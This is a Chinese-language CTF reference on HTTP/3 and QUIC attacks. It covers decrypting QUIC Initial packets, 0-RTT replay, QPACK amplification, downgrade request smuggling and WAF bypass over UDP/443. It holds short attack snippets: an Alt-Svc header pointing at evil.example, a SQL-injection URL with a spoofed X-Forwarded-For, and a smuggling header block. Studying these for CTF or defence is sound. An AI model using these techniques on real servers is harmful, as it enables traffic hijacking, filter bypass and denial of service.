---
title: CTF Web - HTTP/3 与 QUIC：握手解密、QPACK 与降级走私
categories: ["web"]
topics:
  - QUIC 握手与 Initial 解密
  - 0-RTT 与重放
  - HTTP/3 帧与流
  - QPACK 动态表
  - Alt-Svc
  - H3 降级与请求走私
signals:
  - "alt-svc: h3"
  - "HTTP/3"
  - "quic"
  - "QPACK"
  - "0-RTT"
  - "udp/443"
load_when: 题目出现 Alt-Svc/h3、UDP 443、QUIC pcap 或需要绕过只检查 HTTP/1.1 的 WAF/网关时加载。
---
# HTTP/3 与 QUIC：握手解密、QPACK 与降级走私

> **适用版本**: QUIC v1（RFC 9000/9001/9002）；HTTP/3（RFC 9114）；QPACK（RFC 9204）；Alt-Svc（RFC 7838）；HTTP/3 中的 Early Data（RFC 8470）；curl 8.x（ngtcp2/quiche 后端）；aioquic 1.x；Wireshark 4.x
> **最后更新**: 2026-12-03
> **覆盖**: Initial 密钥推导与解密、0-RTT 重放、H3 帧/流模型、QPACK 放大、Alt-Svc 投毒、h3→h2/h1 网关降级走私
> **参考**: 见文末「参考来源」

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 响应头 `alt-svc: h3=":443"; ma=86400`（或 `h3-29`），且 UDP/443 可达。
- `curl --http3-only` 能通、`--http2` 也通，但两者响应头/状态码不一致。
- 题目给 `.pcap`/`.pcapng` 且含 UDP 443 流量；或要求「从流量里拿 flag」。
- 网关/反代是 nginx 1.25+/Caddy/Envoy，配置里出现 `listen 443 quic reuseport`、`http3`。
- WAF 规则只覆盖 HTTP/1.1（`Transfer-Encoding`、`Content-Length` 语义），H3 路径未过滤。
- 响应出现 `Alt-Svc` 指向非本站域名或陌生端口（投毒/劫持迹象）。

### 5 分钟检查清单

```bash
# 1) 是否通告 h3，以及备用端口
curl -sI https://t.example/ | grep -iE 'alt-svc|server'
# 2) 强制走 h3（curl 需带 HTTP/3 支持）
curl -sI --http3-only https://t.example/ -o /dev/null -w 'http_version=%{http_version} code=%{http_code}\n'
# 3) UDP 443 是否真的在听（QUIC 无 TCP 握手，只能靠发包判断）
timeout 3 bash -c 'echo -n "" > /dev/udp/t.example/443' && echo "udp sent"
openssl s_client -connect t.example:443 -alpn h3 -quic 2>&1 | head -20   # openssl 3.2+
# 4) 同一资源两种协议对比
curl -s --http2 https://t.example/x | md5sum; curl -s --http3-only https://t.example/x | md5sum
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| 有 `alt-svc: h3` 但 `--http3-only` 超时 | UDP 被拦或中间设备不支持 → 降级路径才是真入口 |
| h2 与 h3 响应不同（头/体/状态码） | 网关两套解析器，走私或鉴权绕过概率高 |
| 只在 h1 上出现的 WAF 拦截页 | H3 未经 WAF → 直接打 origin |
| pcap 里 QUIC 只有 Initial 包可解 | 后续 1-RTT 需 keylog；flag 常在 Initial/ClientHello 或 0-RTT 里 |
| `Alt-Svc` 指向他域 | 投毒：可把后续请求引到攻击者 QUIC 端点 |

## 核心知识点

### 1. QUIC 握手与 Initial 密钥推导

QUIC 把 TLS 1.3 嵌进传输层：ClientHello 在 Initial 包里，**Initial 用固定盐 + DCID 派生的公开密钥加密**——所以抓包即可解，这是流量题的核心。

```text
initial_secret        = HKDF-Extract(initial_salt, client_dst_connection_id)
client_initial_secret = HKDF-Expand-Label(initial_secret, "client in", "", 32)
key                   = HKDF-Expand-Label(client_initial_secret, "quic key", "", 16)
iv                    = HKDF-Expand-Label(client_initial_secret, "quic iv",  "", 12)
hp                    = HKDF-Expand-Label(client_initial_secret, "quic hp",  "", 16)
```

`initial_salt`（QUIC v1）= `38762cf7f55934b34d179ae6a4c80cadccbb7f0a`。握手完成后切到 Handshake/1-RTT 密钥，**没有 SSLKEYLOGFILE 就解不开**；服务端把 `keylog` 打开时（测试环境常见）可导出。

### 2. 0-RTT 与重放面

0-RTT 允许客户端在首次飞行里带应用数据（`NewSessionTicket.max_early_data_size`）。它**不保证抗重放**：攻击者录下 0-RTT 包重放，服务端若无 anti-replay（票据单次、时间窗、幂等检查）就会重复执行。判定要点：目标是否有 `Early-Data: 1` 语义、是否对 `POST`/转账类接口开 0-RTT。

### 3. HTTP/3 帧与流模型

| 类型 | 值 | 用途 |
| --- | --- | --- |
| DATA | 0x00 | 请求/响应体 |
| HEADERS | 0x01 | 压缩后的头字段块（QPACK） |
| SETTINGS | 0x04 | 连接级参数（含 QPACK 容量/阻塞流数） |
| GOAWAY | 0x07 | 优雅关闭（id 为流 id 或 push id） |
| MAX_PUSH_ID / PUSH_PROMISE | 0x0d / 0x05 | 服务端推送 |

单向流按类型前缀区分：`0x00` 控制流、`0x01` 推送流、`0x02` QPACK encoder、`0x03` QPACK decoder；请求用双向流。H3 **禁用**连接级头：`Connection`、`Keep-Alive`、`Proxy-Connection`、`Transfer-Encoding`、`Upgrade` 出现即 malformed（`H3_MESSAGE_ERROR`），这是 H3 与 H1 走私差异的根源。

### 4. QPACK 与头压缩风险

QPACK 用「静态表 + 动态表 + 两个单向流」做头压缩：encoder 流发插入/复制指令，decoder 流回确认。风险点：

- **放大**：极小的压缩块解出巨大头部（Header Accordion 类攻击），单请求可让服务端内存/CPU 暴涨。
- **阻塞**：`SETTINGS_QPACK_BLOCKED_STREAMS` 内可让请求流排队等动态表更新，慢速 encoder 即可拖住大量请求。
- **状态串扰**：动态表按连接共享，同连接多请求互相影响；HTTP/2 的 HPACK 攻击思路在 QPACK 上以「表容量 + 驱逐」形式重现。

### 5. Alt-Svc 与降级链

`Alt-Svc: h3=":443"; ma=86400, h3-29=":443"` 告诉客户端「同一资源可用 h3 访问」，`ma` 是缓存秒数。攻击面：响应头可控时（反射、缓存投毒）把 `Alt-Svc` 指到攻击者端点，后续同源请求会**静默**改道；删掉 `Alt-Svc` 则客户端回退 h2/h1。

### 6. H3→h2/h1 网关的语义差异表

| 维度 | HTTP/1.1 | HTTP/2 | HTTP/3 |
| --- | --- | --- | --- |
| 消息边界 | CL / TE / 连接关闭 | DATA 帧 + END_STREAM | DATA 帧 + FIN |
| 连接级头 | 合法（`Connection`/`TE`） | 禁止（除 `te: trailers`） | 禁止，且更严格 |
| 主机标识 | `Host` | `:authority` | `:authority`（`Host` 需一致） |
| 头名大小写 | 不敏感 | 必须小写 | 必须小写 |
| 伪头顺序 | 无 | `:method` 等在前 | 同 h2 |

反代把 h3 请求翻译成 h1 发往后端时，若翻译器保留了 `Transfer-Encoding` 或对重复 `:path` 取值不一致，就出现「前端一个请求、后端两个请求」。

## 攻击链与解题流程

### Step 1：确认 h3 通道与解析差异

```bash
# 同一路径三种协议各取一次，diff 头与体
for v in --http1.1 --http2 --http3-only; do
  echo "== $v"; curl -s $v -D - https://t.example/protected -o /tmp/body.$v | head -15; done
diff <(curl -s --http2 https://t.example/protected) <(curl -s --http3-only https://t.example/protected)
```

前提：curl 编译了 HTTP/3（`curl -V` 里出现 `HTTP3`/`ngtcp2`/`quiche`）。失败分支：h3 不通则 UDP 被墙，回到「Alt-Svc 投毒」或纯 pcap 分析。

### Step 2：解 pcap 里的 Initial 包

```bash
tshark -r cap.pcapng -d udp.port==443,quic -Y 'quic' -V | head -80
# 有 keylog 时（服务端/客户端开了 SSLKEYLOGFILE）：
tshark -r cap.pcapng -o tls.keylog_file:sslkeys.log -d udp.port==443,quic -Y 'http3' -T fields -e http3.headers
```

没 keylog 时只有 Initial 可解（ClientHello、SNI、ALPN、部分 0-RTT 明文），Handshake/1-RTT 需要自己按 `client_initial_secret` 推导（见核心知识点 §1）。失败分支：包是 v2/draft 版本，盐与标签不同，先看版本号字段（`0x00000001` 才是 v1）。

### Step 3：Alt-Svc 投毒

```http
HTTP/1.1 200 OK
Content-Type: text/html
Alt-Svc: h3="evil.example:443"; ma=86400
```

前提：响应头部分可控（CRLF 注入、缓存投毒、或被代理拼接）。成功后客户端在 `ma` 时间内把同源请求发到攻击者 QUIC 端点——攻击者可用自签证书吗？QUIC 仍校验 TLS 证书与 SNI，所以需要能签该域名的证书或利用客户端校验缺陷；CTF 里通常用「同域不同端口 + 未校验端口」简化。

### Step 4：h3 直打绕过 WAF

```bash
# WAF 只挂在 TCP/443 的 h1/h2 上，UDP/443 直达后端
curl -s --http3-only "https://t.example/api/admin?x=%27%20or%201=1--" -H 'X-Forwarded-For: 127.0.0.1'
```

前提：LB 同时监听 TCP 与 UDP，但 WAF 只在 TCP 链路。失败分支：后端统一由一个支持 h3 的网关处理，则差异消失，转 Step 5。

### Step 5：降级走私（H3 前端 + h1 后端）

H3 里 `Transfer-Encoding` 是非法的，但若网关把 h3 头**原样**翻译成 h1 发给后端，就会注入连接级语义：

```text
# 概念示意：h3 HEADERS 里带 TE（畸形请求）
:method: POST
:path: /upload
:authority: t.example
content-length: 0
transfer-encoding: chunked
```

后端看到 `TE: chunked` 与 `CL: 0` 并存即进入 CL.TE 分歧。判据：发一个「h3 合法但 h1 非法」的请求，看后端是否返回 h1 风格错误（`400 Bad Request` 且带 `Server: nginx`）——前端若真是纯 h3 栈不会产生这种响应。

### Step 6：0-RTT 重放与最终验证

录下带 `Early-Data` 的 0-RTT 请求，重发同一包。若目标对状态变更接口（改密/下单）返回成功两次，即确认无 anti-replay。验证方式：对比两次响应与数据库副作用，而不是只看状态码。

## 常见变体与绕过

- **UDP 绕过网络策略**：只封 TCP 的出口策略下，QUIC 仍可出网（隐蔽信道/隧道）。
- **h3 与 h2 的伪头冲突**：`Host` 与 `:authority` 不一致时不同实现取值不同 → 主机头绕过/缓存串味。
- **QPACK 放大**：伪造极小压缩块请求大头部（`MAX_FIELD_SECTION_SIZE` 未限），配合并发打内存。
- **blocked streams 拖死**：故意不发 encoder 流更新，让 `QPACK_BLOCKED_STREAMS` 内的请求全部挂起。
- **Initial 放大/反射**：伪造源地址发 Initial，服务端回包大于请求（受 3 倍限制与 Retry token 约束）。
- **连接迁移与亲和性**：QUIC 支持 NAT rebinding，负载均衡按四元组粘滞时会被绕过，导致鉴权状态错配。
- **pcap 解码取巧**：flag 常藏在 SNI、ALPN 列表、0-RTT 明文或 `:path` 里，不必解 1-RTT。
- **降级到 h1 时头顺序变化**：重复头（两个 `Content-Length`）在 h2/h3 被禁，但翻译器可能合并成逗号列表。

## 工具与脚本模板

### curl 的 h3 用法

```bash
curl -V | grep -iE 'http3|ngtcp2|quiche'    # 确认编译支持
curl --http3-only -sS -D - https://t.example/ -o /dev/null
curl --http3 -sS --resolve t.example:443:203.0.113.10 https://t.example/   # 强制目标 IP
```

### aioquic 客户端（需实测）

```bash
python3 -m pip install aioquic
python3 -m examples.http3_client --insecure https://t.example/    # 仓库 examples 目录下运行
# 或直接用仓库脚本：python3 examples/http3_client.py https://t.example/
```

### tshark 解 QUIC

```bash
tshark -r cap.pcapng -d udp.port==443,quic -Y 'quic.long.packet_type == 0' -T fields -e quic.dcid -e quic.version
tshark -r cap.pcapng -o tls.keylog_file:sslkeys.log -Y 'http3' -T json | head -40
```

### 从 pcap 提取初包明文（Python + scapy 思路）

```python
# 需实测：读 pcap → 取 UDP 443 payload → 按 RFC 9001 §5 解密 Initial → 解析 CRYPTO 帧里的 ClientHello
from scapy.all import rdpcap
for p in rdpcap("cap.pcapng"):
    if p.haslayer("UDP") and p["UDP"].dport == 443:
        print(p["UDP"].payload.original[:32].hex())   # long header: flags/dcid/...
```

## 易错点与验证

| 易错点 | 如何确认假设 |
| --- | --- |
| 以为有 `Alt-Svc` 就一定走 h3 | 用 `--http3-only` 实测；`--http3` 只是「允许」而非强制 |
| 拿 h2 的走私 payload 直接打 h3 | H3 禁止 `TE`/`Connection`，先确认网关是否原样翻译 |
| pcap 里全是 Handshake 包还想硬解 | 无 keylog 只能解 Initial；先看 `quic.long.packet_type` |
| 把 v2 当 v1 算盐 | 读 version 字段，v1 是 `0x00000001`，盐只有 v1 那一个 |
| 0-RTT 重放只看状态码 | 对比副作用/计数，200 可能来自幂等返回 |
| 忽略 QUIC 证书校验 | `--insecure` 只在测试用；真实投毒需要有效证书 |
| 用 `nmap -sU` 判断 QUIC | 无响应≠关闭（QUIC 不回无状态错误），看握手是否完成 |

## 进阶方向

- QPACK 动态表侧信道与跨请求串扰（同连接多路复用下的隐私泄漏）。
- ECH（Encrypted Client Hello）后，SNI 不再是明文入口，流量分析需转向包长/时序。
- MASQUE / CONNECT-UDP（RFC 9298）作为代理隧道，与 SSRF 结合打内网 UDP 服务。
- QUIC 版本协商与 grease 字段：版本降级/拒绝服务面。
- HTTP/3 与 HTTP/2 混合部署下的统一鉴权：网关只校验一条链路是常见漏洞。

## 参考来源

- [RFC 9114: HTTP/3](https://www.rfc-editor.org/rfc/rfc9114) — 访问于 2026-12-03
- [RFC 9001: Using TLS to Secure QUIC](https://www.rfc-editor.org/rfc/rfc9001) — 访问于 2026-12-03
- [RFC 9204: QPACK: Field Compression for HTTP/3](https://www.rfc-editor.org/rfc/rfc9204) — 访问于 2026-12-03
- [RFC 7838: HTTP Alternative Services](https://www.rfc-editor.org/rfc/rfc7838) — 访问于 2026-12-03
- [RFC 8470: Using Early Data in HTTP](https://www.rfc-editor.org/rfc/rfc8470) — 访问于 2026-12-03
- [curl: HTTP/3 support](https://curl.se/docs/http3.html) — 访问于 2026-12-03
- [aioquic: HTTP/3 client example](https://github.com/aiortc/aioquic/blob/main/examples/http3_client.py) — 访问于 2026-12-03
- [FoxIO: Header Accordion — QPACK amplification attacks against HTTP/3](https://foxio.io/blog/header-accordions-qpack-amplification-attacks-against-http-3-servers) — 访问于 2026-12-03
- [Decrypting a QUIC Initial packet](https://shorenet.co.uk/developer/posts/decrypting-a-quic-initial-packet/) — 访问于 2026-12-03
